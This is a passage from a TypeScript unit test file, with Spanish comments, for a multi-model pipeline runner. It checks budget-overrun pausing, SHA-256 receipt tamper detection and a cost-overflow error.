    expect(resMultiAutor.estado).toBe("rechazado-diversidad");

    // (3B-i) Exceso de presupuesto en la ÚLTIMA etapa ($500 > $1) NO puede devolver `completado`
    const resExcesoFinal = await ejecutarPipelineEquipos({
      idPipeline: "rt120-exceso-final",
      presupuestoMaxUSD: 1.0,
      etapas: [
        {
          id: "build",
          papel: "construir",
          modelo: "claude-code/sonnet",
          dominio: "codigo",
          ejecutar: async () => ({
            salida: "caro",
            costeUSD: 500,
            entradaVerificacion: { pruebas: { ejecutadas: 1, pasadas: 1, fallidas: 0 } },
          }),
        },
      ],
    });
    expect(resExcesoFinal.estado).toBe("pausado-presupuesto");
    expect(verificarReciboPipeline(resExcesoFinal).valido).toBe(true);
    // Alterar `duracionMs` rompe el sello SHA-256 del pipeline
    const mutDur = {
      ...resExcesoFinal,
      etapas: [{ ...resExcesoFinal.etapas[0]!, duracionMs: resExcesoFinal.etapas[0]!.duracionMs + 999 }],
    };
    expect(verificarReciboPipeline(mutDur).valido).toBe(false);

    // (3B-ii) Overflow `9e307 + 9e307 -> Infinity` en costeTotalUSD falla con RangeError
    await expect(
      ejecutarPipelineEquipos({
        idPipeline: "rt120-overflow",
        presupuestoMaxUSD: 1e308,
        etapas: [
          {
            id: "e1",
            papel: "investigar",
            modelo: "xai/grok-4",
            dominio: "codigo",
            ejecutar: async () => ({ salida: 1, costeUSD: 9e307, entradaVerificacion: { pruebas: { ejecutadas: 1, pasadas: 1, fallidas: 0 } } }),
          },
          {
            id: "e2",
            papel: "construir",
            modelo: "claude-code/sonnet",
            dominio: "codigo",
            ejecutar: async () => ({ salida: 2, costeUSD: 9e307, entradaVerificacion: { pruebas: { ejecutadas: 1, pasadas: 1, fallidas: 0 } } }),
          },
        ],
      }),
    ).rejects.toThrow(/desbordamiento/i);
  });
});
